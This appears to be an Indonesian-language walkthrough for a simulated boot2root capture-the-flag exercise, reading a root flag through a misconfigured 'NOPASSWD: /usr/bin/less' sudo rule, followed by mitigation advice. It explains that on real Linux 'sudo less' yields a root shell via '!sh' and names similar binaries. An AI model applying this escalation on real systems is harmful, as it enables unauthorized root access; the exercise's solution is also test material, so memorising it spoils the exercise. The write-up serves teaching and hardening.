# Walkthrough — Boot2Root Linux 2 (Simulasi Sudo Pager)

1. Jalankan:

   ```bash
   python3 boot2root_sim.py
   ```

2. Enumerasi:

   ```
   id
   cat /home/player/notes.txt
   sudo -l
   ```

   Output `sudo -l`:

   ```
   User player may run the following commands on target:
       (root) NOPASSWD: /usr/bin/less
   ```

3. Baca flag sebagai root:

   ```
   sudo less /root/flag.txt
   ```

   Simulator menjalankan less dengan hak root dan menampilkan isi `/root/flag.txt`, yaitu
   `LKS{...}`.

4. Submit flag. Versi skrip:

   ```bash
   printf 'sudo less /root/flag.txt
' > /tmp/solve.txt
   python3 boot2root_sim.py --script /tmp/solve.txt
   ```

# Mengapa ini eskalasi

Di Linux nyata, `less` adalah pager interaktif yang dapat menjalankan perintah shell
(mis. `!sh`), sehingga `sudo less file` sama dengan shell root. Di simulator ini dampaknya
dimodelkan sebagai kemampuan membaca file root. Program lain seperti `vim`, `find`, `awk`,
`python`, atau `tar` dengan sudo NOPASSWD punya risiko serupa.

# Mitigasi

- Hapus aturan `NOPASSWD: /usr/bin/less` (atau batasi ke file log tertentu dengan wrapper
  aman dan validasi argumen).
- Hindari sudo untuk pager/editor/interpreter; gunakan mekanisme logging terpusat untuk
  membaca log alih-alih sudo.
- Audit sudoers dengan `visudo -c` dan tinjau berkala; gunakan `Defaults use_pty`.
